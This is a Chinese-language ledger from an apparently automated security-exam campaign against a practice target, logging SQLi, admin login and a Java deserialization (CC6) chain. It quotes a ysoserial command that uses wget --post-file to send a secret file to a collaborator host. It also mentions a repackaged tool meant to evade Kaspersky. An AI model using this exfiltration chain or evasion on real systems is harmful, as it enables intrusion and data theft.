# STATE — psxam Stage 3 攻坚(编排台账)

- 更新: 2026-11-24 21:50
- 模式: AUTO_FIRST + LITE + RESUME(自 sess_d3ae1a41 重建)
- 阶段: **ACCEPTED — 练习考试 3/3 通关**
- 冻结来源: AUTO_FROZEN(非人工批准)

## 最终结果(全有工具证据)

- **Stage 3 攻破**: 自定义 Java translet + CC6 链, GET /admin 触发 → /x/alive + /x/s?d=solution-ak2SAWpN33p4aSjlZPci5tBgvdV84p3B 双信标命中 exploit server access log → POST /submitSolution answer=<secret> → {"correct":true} → 官方页 "Congratulations — You've passed the practice exam"。
- 实例: 0ade00ab04db16dd8048035d00b0006f (2h 窗口内完成, 仍有余量)。
- F-020 入台账, 累计 20 findings。
- 连带验证: 本实例上 CC6+curl / +wget / +wget --post-file 信标全命中 — exec gadget 实际可用, 上一轮 24 gadget 零信标的"白名单"结论作废。

## 核心打法(本轮 D2 决策)

纯 JDK translet 载具一次裁决两个未知(CC 在不在、wget 在不在), 且直接完成文件读+外传, 不依赖任何外部二进制。javassist 免 javac 生成(本机纯 JRE), 本地 E2E 验证三条信标路径全通后才烧窗口 — 所有管线错误在窗口外修完。

## 关键物证路径

- 台账: engagements/psxam/state.db(findings=20)、audit.jsonl
- 载荷生成器: scripts/TransletGen.bsh(免javac)、scripts/ps_translet.py(wrapper, `python ps_translet.py "<EXP-URL>"` 重生成)
- 总攻: scripts/ps_translet_attack.py(SQLi→admin登录→矩阵触发)、scripts/ps_translet_monitor.py(access log 轮询→解码 secret→自动提交)
- access log 证据: engagements/psxam/evidence/accesslog_monitor.txt
- 上一轮遗留疑点(本轮 grill 裁决, 见 DECISIONS.md): "白名单终局"结论已撤销。

## 权威事实(全部有工具证据)

1. Stage 1/2 已确认(XSS eval 链 + SQLi organize_by),Stage 3 未破。
2. admin-prefs cookie = URL 编码的 base64(gzip(Java 序列化 AdminPrefs));伪造 AdminPrefs → 200,gadget → 500。
3. 24 gadget(含 CC1-7、CBU1、Jdk7u21 等)× wget 信标 → 全 500、零信标(accesslog_beacon.txt 证实)。
4. 官方 hints 明确: **ysoserial 是考试预期第三方工具**;出站流量只放行 Collaborator + 集成 exploit server。
5. r00tpgp 2021 攻略: `ysoserial CC6 'wget --post-file /home/carlos/secret <collab>' | gzip -f | base64 -w0` → URL 编码 → admin-prefs;作者最终 CC6 生效,CC5 有人失败。
6. Nappi 2025-08 攻略: 同机制(Java Deserialization Scanner + ysoserial + CommonsCollections + Collaborator)。
7. Java 1.8.0_511 JRE 在手,**javac 无**;utils-bundle.jar(重打包 ysoserial,Kaspersky 规避)可生成 CC5(2088B,aced0005 开头)。
8. 守护进程(8895)已死;后期脚本走裸 socket,无需守护。
9. 上一窗口已过期(最后探针 11-24 01:53,现 20:30);考试需从 examapps 重新 START。

## 关键物证路径

- 台账: engagements/psxam/audit.jsonl(2157 行)
- 攻略: engagements/psxam/evidence/{r00tpgp_archive.txt, nappi_exam1_full.txt, dingyshark_readme.md, hints_full.txt, exam-desc.txt}
- 工具: tools/utils-bundle.jar(有效)、tools/ysoserial.jar(哈希可能被 Kaspersky 标记)
- 脚本: scripts/ps_gadget_v2.py、scripts/ps_deser_v2.py(编码变体已测,结果未收)

## 上一轮遗留疑点(本轮 grill 裁决)

- "白名单终局"结论**撤销**: exec 失败(weg 缺失)与类缺失的 500 同构,且官方明确 ysoserial 是预期工具 → sink 未被硬化。
